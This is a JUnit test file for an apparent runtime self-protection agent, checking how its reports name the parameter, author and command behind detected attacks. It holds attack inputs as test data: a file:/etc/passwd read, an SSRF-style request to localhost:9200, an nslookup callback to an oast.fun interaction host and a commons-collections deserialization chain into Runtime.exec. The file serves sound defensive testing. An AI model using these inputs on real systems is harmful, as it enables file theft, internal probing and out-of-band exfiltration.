package io.ohmyrasp.agent.core;

import static io.ohmyrasp.agent.core.Seen.connect;
import static io.ohmyrasp.agent.core.Seen.read;
import static io.ohmyrasp.agent.core.Seen.resolve;
import static io.ohmyrasp.agent.core.Seen.start;
import static io.ohmyrasp.agent.core.Seen.startScript;
import static org.junit.jupiter.api.Assertions.assertEquals;

import org.junit.jupiter.api.Test;

/** Somebody reads about an attack and wants to know who did what, and where to look. */
class ReportTest {

  /** Every page is asked for by a path. Somebody who also sends the same as a parameter chose it there. */
  @Test
  void aReportNamesTheParameterAndNotThePath() {
    assertEquals("query file", read("/etc/passwd").sends("path", "/files//etc/passwd").sends("query file", "file:/etc/passwd").judged().place());
    assertEquals("query file", read("/etc/passwd").sends("query file", "file:/etc/passwd").sends("path", "/files//etc/passwd").judged().place());
    assertEquals("query host", connect("http://localhost:9200/_cat").sends("path", "/proxy/host=localhost:9200").sends("query host", "localhost:9200").judged().place());
    assertEquals("path", read("/etc/passwd").sends("path", "/files//etc/passwd").judged().place());
  }

  /** The name of the program stands in a database. The script came with a message, and that is what somebody can look into. */
  @Test
  void aReportNamesSomebodyRatherThanNobody() {
    Verdict verdict = startScript("echo done", "/opt/jobs/run-the-daily-job", "/tmp/job.sh").sends("message", "echo done").byPeer().fromNearby().judged();
    assertEquals(Author.OUTSIDE, verdict.author());
    assertEquals("echo done", verdict.part());
  }

  @Test
  void aReportShowsTheWholeCommandOfAKnownAttack() {
    Verdict verdict = start("nslookup", "-type=txt", "x1.oast.fun").judged();
    assertEquals(Choice.KNOWN_ATTACK, verdict.choice());
    assertEquals("nslookup -type=txt x1.oast.fun", verdict.part());
  }

  /** Whoever wrote it, only attackers do that. */
  @Test
  void nobodyIsNamedForAKnownAttack() {
    assertEquals(Author.UNKNOWN, resolve("x1.oast.fun").sends("query host", "x1.oast.fun").judged().author());
  }

  /** That an object stream chose the program says more than what the program is known for. */
  @Test
  void aReportSaysFirstWhoChoseTheProgram() {
    start("nslookup", "x1.oast.fun").through("jdk java.lang.Runtime.exec", "!file org.apache.commons.collections.functors.InvokerTransformer.transform",
        "!jdk java.io.ObjectInputStream.readObject").isBlocked(Choice.START_PROGRAM);
  }
}
